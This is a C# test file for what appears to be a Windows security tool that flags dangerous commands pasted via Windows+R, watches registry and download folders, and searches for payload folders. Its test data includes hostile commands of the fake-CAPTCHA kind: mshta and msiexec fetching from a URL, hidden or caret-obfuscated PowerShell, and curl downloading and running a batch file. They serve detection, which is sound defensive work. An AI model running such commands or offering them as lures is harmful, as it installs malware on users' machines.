using Microsoft.Win32;
using Sniffles.Core;
using Sniffles.Core.Checks;
using Sniffles.Core.Fixes;

namespace Sniffles.Tests;

public class PastedCommandTests
{
    private static Severity? Check(string command) => PastedCommands.Evaluate(new("Windows+R", command))?.Severity;

    [Theory]
    [InlineData(@"mshta https://example.test/a # I am not a robot: ID 4821", Severity.Danger)]
    [InlineData(@"powershell -w hidden -c ""start x""", Severity.Danger)]
    [InlineData(@"powershell -WindowStyle Hidden -File x.ps1", Severity.Danger)]
    [InlineData(@"p^owershell -w 1 x", Severity.Danger)]
    [InlineData(@"msiexec /qn /i https://example.test/a.msi", Severity.Danger)]
    [InlineData(@"cmd /c curl https://example.test/a -o %TEMP%\a.bat & %TEMP%\a.bat", Severity.Danger)]
    [InlineData(@"cmd /c start x && rem Cloudflare verification 8812", Severity.Danger)]
    [InlineData(@"rundll32 \\example.test@SSL\files\a.dll,Go & rem x", Severity.Danger)]
    [InlineData(@"curl https://example.test/file.zip", Severity.Review)]
    [InlineData(@"cmd /k ping https://example.test", Severity.Review)]
    public void Flags_what_fake_robot_checks_ask_for(string command, Severity expected) => Assert.Equal(expected, Check(command));

    [Theory]
    [InlineData("cmd")]
    [InlineData("msconfig")]
    [InlineData("%temp%")]
    [InlineData("regedit")]
    [InlineData("powershell")]
    [InlineData("cmd /k ipconfig /all")]
    [InlineData("cmd /c sfc /verifyonly")]
    [InlineData("https://www.google.com")]
    [InlineData(@"C:\Users\Me\Downloads")]
    [InlineData(@"\\server\share\tools")]
    [InlineData(@"cmd /c C:\Users\Me\tools\backup.bat")]
    [InlineData(@"msiexec /i C:\Users\Me\Downloads\setup.msi")]
    public void Leaves_ordinary_commands_alone(string command) => Assert.Null(Check(command));

    [Theory]
    [InlineData(@"cmd\1", "cmd")]
    [InlineData(@"C:\Users\", @"C:\Users\")]
    [InlineData(@"\1", "")]
    public void Reads_what_windows_stored(string stored, string expected) => Assert.Equal(expected, PastedCommands.Clean(stored));

    [Fact]
    public void Knowing_one_command_does_not_hide_the_next()
    {
        var (first, second) = (PastedCommands.Evaluate(new("Windows+R", "curl https://example.test/1"))!, PastedCommands.Evaluate(new("Windows+R", "curl https://example.test/2"))!);
        Assert.NotEqual(first.Location, second.Location);
    }

    [Fact]
    public void A_startup_entry_that_installs_from_the_internet_is_flagged()
    {
        Assert.Equal(Severity.Danger, CommandRules.Check("msiexec /q /i https://example.test/a.msi")?.Severity);
        Assert.Null(CommandRules.Check(@"msiexec /i ""C:\Program Files\App\app.msi"" SERVER=https://example.test"));
    }
}

public class DriverTests
{
    [Theory]
    [InlineData(0, true, true, null)]             // memory integrity includes the list
    [InlineData(1, true, true, null)]
    [InlineData(0, true, false, Severity.Review)]
    [InlineData(0, false, false, Severity.Review)]
    [InlineData(1, true, false, Severity.Info)]
    [InlineData(null, true, false, Severity.Info)]
    [InlineData(null, false, false, null)]        // this PC can't, so there is nothing to advise
    [InlineData(1, false, false, null)]
    public void Only_says_what_the_user_can_act_on(int? blocklist, bool possible, bool running, Severity? expected) =>
        Assert.Equal(expected, ProtectionCheck.EvaluateDrivers(blocklist, possible, running)?.Severity);
}

public class WatchGuardTests
{
    private const string Mine = @"""C:\Program Files\Sniffles\Sniffles.exe"" --watch";
    private static readonly byte[] Allowed = [2, 0, 0], Refused = [3, 0, 0];

    [Fact]
    public void Knows_who_switched_it_off()
    {
        Assert.Equal(WatchState.Off, WatchGuard.State(null, null, null));
        Assert.Equal(WatchState.On, WatchGuard.State(Mine, Mine, null));
        Assert.Equal(WatchState.On, WatchGuard.State(Mine, Mine, Allowed));
        Assert.Equal(WatchState.On, WatchGuard.State(null, Mine, null)); // switched on in 0.6
        Assert.Equal(WatchState.Removed, WatchGuard.State(Mine, null, null));
        Assert.Equal(WatchState.Removed, WatchGuard.State(Mine, "", null));
        Assert.Equal(WatchState.Changed, WatchGuard.State(Mine, @"C:\Users\Me\AppData\evil.exe --watch", null));
        Assert.Equal(WatchState.Blocked, WatchGuard.State(Mine, Mine, Refused));
        Assert.Equal(WatchState.Off, WatchGuard.State(null, "something else", null));
    }

    [Fact]
    public void Only_trouble_needs_explaining()
    {
        foreach (var state in Enum.GetValues<WatchState>())
            Assert.Equal(state is WatchState.On or WatchState.Off, WatchGuard.Explain(state) is null);
    }
}

public class DownloadFolderTests
{
    [Fact]
    public void Reads_the_folders_from_a_chrome_profile()
    {
        const string json = """{"download":{"default_directory":"D:\\Films"},"savefile":{"default_directory":"E:\\Work"}}""";
        Assert.Equal([@"D:\Films", @"E:\Work"], DownloadFolders.Chromium(json, true));
        Assert.Equal([@"D:\Films"], DownloadFolders.Chromium(json, false));
        Assert.Empty(DownloadFolders.Chromium("""{"download":{"default_directory":""},"savefile":7}""", true));
        Assert.Empty(DownloadFolders.Chromium("[]", true));
    }

    [Fact]
    public void Reads_the_folder_from_firefox_only_when_it_is_in_use()
    {
        const string folder = """user_pref("browser.download.dir", "D:\\My \"stuff\"");""";
        Assert.Equal(["D:\\My \"stuff\""], DownloadFolders.Firefox($"user_pref(\"browser.download.folderList\", 2);\r\n{folder}\r\n".Replace("\r\n", "\n")));
        Assert.Empty(DownloadFolders.Firefox($"user_pref(\"browser.download.folderList\", 1);\n{folder}\n"));
        Assert.Empty(DownloadFolders.Firefox(folder));
    }

    [Fact]
    public void Always_watches_downloads()
    {
        Assert.Contains(SecondOpinionCheck.Downloads(), DownloadFolders.ToWatch(), StringComparer.OrdinalIgnoreCase);
        Assert.All(DownloadFolders.ToWatch(), f => Assert.True(Directory.Exists(f)));
    }
}

public sealed class AnswerMemoryTests : IDisposable
{
    private readonly string _root = Directory.CreateTempSubdirectory("sniffles-memory").FullName;
    private readonly DateTime _now = new(2026, 12, 27, 12, 0, 0, DateTimeKind.Utc);
    private string Store => Path.Combine(_root, "asked.json");
    private AnswerMemory Open(double daysLater = 0, string antivirus = "Avast") => new(Store, antivirus, _now.AddDays(daysLater));
    public void Dispose() => Directory.Delete(_root, true);

    [Fact]
    public void Forgets_in_time()
    {
        var memory = Open();
        memory.Remember("A");
        memory.Save();
        var old = _now.AddDays(-100);
        Assert.True(Open().Knows("A", old));
        Assert.True(Open(6.9).Knows("A", old));
        Assert.False(Open(7.1).Knows("A", old));
        Assert.True(Open(0.9).Knows("A", _now));   // arrived today, so ask again tomorrow
        Assert.False(Open(1.1).Knows("A", _now));
        Assert.False(Open(-1).Knows("A", old));    // an answer from the future is no answer
        Assert.False(Open().Knows("B", old));
        Assert.False(Open(antivirus: "Defender").Knows("A", old));
    }

    [Fact]
    public void A_broken_file_only_means_asking_again()
    {
        foreach (var text in new[] { "", "nonsense", "null", "{}", """{"Antivirus":"Avast","Quiet":null}""", """{"Antivirus":"Avast","Quiet":{"A":"soon"}}""" })
        {
            File.WriteAllText(Store, text);
            Assert.False(Open().Knows("A", _now));
        }
    }

    [Fact]
    public void Nothing_is_remembered_without_a_file()
    {
        var memory = AnswerMemory.None;
        memory.Remember("A");
        memory.Save();
        Assert.False(memory.Knows("A", DateTime.MinValue));
    }

    [Fact]
    public void Only_new_content_is_asked_about_again()
    {
        var files = Directory.CreateDirectory(Path.Combine(_root, "files")).FullName;
        string In(string name) => Path.Combine(files, name);
        File.WriteAllText(In("fine.js"), "fine");
        File.WriteAllText(In("bad.js"), "bad");
        File.WriteAllText(In("quiet.js"), "no answer");
        List<string> Ask()
        {
            var asked = new List<string>();
            var memory = new AnswerMemory(Store, "Avast", DateTime.UtcNow);
            SecondOpinionCheck.Ask(new CheckContext(new SignatureVerifier(), default), [files],
                (content, name) => { asked.Add(Path.GetFileName(name)); return content.Length == 3 ? true : content.Length > 8 ? null : false; }, TimeSpan.FromSeconds(20), memory);
            memory.Save();
            return asked.Order().ToList();
        }
        Assert.Equal(["bad.js", "fine.js", "quiet.js"], Ask());
        Assert.Equal(["bad.js", "quiet.js"], Ask()); // harmful and unanswered are always asked again

        // Swapped for something else, with the same name, size and date.
        var date = File.GetLastWriteTimeUtc(In("fine.js"));
        File.WriteAllText(In("fine.js"), "evil");
        File.SetLastWriteTimeUtc(In("fine.js"), date);
        Assert.Equal(["bad.js", "fine.js", "quiet.js"], Ask());

        Assert.DoesNotContain("fine.js", File.ReadAllText(Store)); // names can be private
    }
}

public sealed class RegistryWatchTests : IDisposable
{
    private readonly string _path = $@"Software\SnifflesTests\{Guid.NewGuid():N}";
    private readonly RegistryKey _key;
    public RegistryWatchTests() => _key = Registry.CurrentUser.CreateSubKey(_path);

    public void Dispose()
    {
        _key.Dispose();
        Registry.CurrentUser.DeleteSubKeyTree(_path, false);
    }

    private RegistryWatch? Watch(Action changed, bool subkeys = false) => RegistryWatch.Start(RegistryHive.CurrentUser, RegistryView.Registry64, _path, subkeys, changed);

    [Fact]
    public void Notices_every_change_until_it_is_closed()
    {
        using var noticed = new SemaphoreSlim(0);
        var watch = Watch(() => noticed.Release())!;
        Assert.False(noticed.Wait(300));
        for (var i = 0; i < 3; i++)
        {
            _key.SetValue("App", i);
            Assert.True(noticed.Wait(5000), $"change {i}");
        }
        watch.Dispose();
        _key.SetValue("App", 9);
        Assert.False(noticed.Wait(300));
        watch.Dispose(); // twice does no harm
    }

    [Fact]
    public void Knows_when_the_key_is_gone()
    {
        using var noticed = new SemaphoreSlim(0);
        using var watch = Watch(() => noticed.Release())!;
        Assert.True(watch.IsAlive);
        Registry.CurrentUser.DeleteSubKeyTree(_path);
        Assert.True(noticed.Wait(5000));
        Assert.False(watch.IsAlive);
        Assert.Null(Watch(() => { }));
    }

    [Fact]
    public void A_history_line_can_be_taken_off_and_put_back()
    {
        var folder = Directory.CreateTempSubdirectory("sniffles-history").FullName;
        try
        {
            var vault = new Vault(folder);
            _key.SetValue("a", @"curl https://example.test\1");
            vault.Apply("x", RegistryValueChange.For(RegistryHive.CurrentUser, RegistryView.Registry64, _path, _key, "a")! with { IsHistory = true });
            Assert.Null(_key.GetValue("a"));
            var record = Assert.Single(new Vault(folder).List());
            Assert.Equal("I've dealt with it", record.Change.Label);
            vault.Undo(record);
            Assert.Equal(@"curl https://example.test\1", _key.GetValue("a"));
        }
        finally { Directory.Delete(folder, true); }
    }
}

public sealed class FolderSearchTests : IDisposable
{
    private readonly string _root = Directory.CreateTempSubdirectory("sniffles-search").FullName;
    public void Dispose() => Directory.Delete(_root, true);

    private int Search(string relative)
    {
        // Empty files; nothing here can run.
        var folder = Directory.CreateDirectory(Path.Combine(_root, relative)).FullName;
        foreach (var name in new[] { "a.csproj", "b.cmd", "c.resx" }) File.WriteAllText(Path.Combine(folder, name), "");
        var context = new CheckContext(new SignatureVerifier(), default);
        PayloadFolderCheck.Search(context, _root, Path.Combine(_root, "missing"));
        return context.Findings.Count(f => f.Location == folder);
    }

    [Theory]
    [InlineData("", 1)]
    [InlineData(@"1", 1)]
    [InlineData(@"1\2", 1)]
    [InlineData(@"1\2\3", 1)]
    [InlineData(@"1\2\3\4\5\6", 1)]
    [InlineData(@"1\2\3\4\5\6\7", 0)]
    [InlineData(@"node_modules\2", 0)]
    [InlineData(@"1\node_modules\3", 0)]
    [InlineData(@"1\2\3\node_modules\5", 0)]
    [InlineData(@"1\Vault\3", 1)] // only our own vault is skipped
    public void Every_level_is_searched_once(string relative, int expected) => Assert.Equal(expected, Search(relative));

    [Fact]
    public void Counts_every_folder_once()
    {
        for (var i = 0; i < 5; i++) Directory.CreateDirectory(Path.Combine(_root, $"{i}", "a", "b", "c"));
        var context = new CheckContext(new SignatureVerifier(), default);
        PayloadFolderCheck.Search(context, _root);
        Assert.Equal(21, context.ItemsChecked);
    }

    [Fact]
    public void Can_be_stopped()
    {
        using var stop = new CancellationTokenSource();
        stop.Cancel();
        Assert.ThrowsAny<OperationCanceledException>(() => PayloadFolderCheck.Search(new CheckContext(new SignatureVerifier(), stop.Token), _root));
    }
}
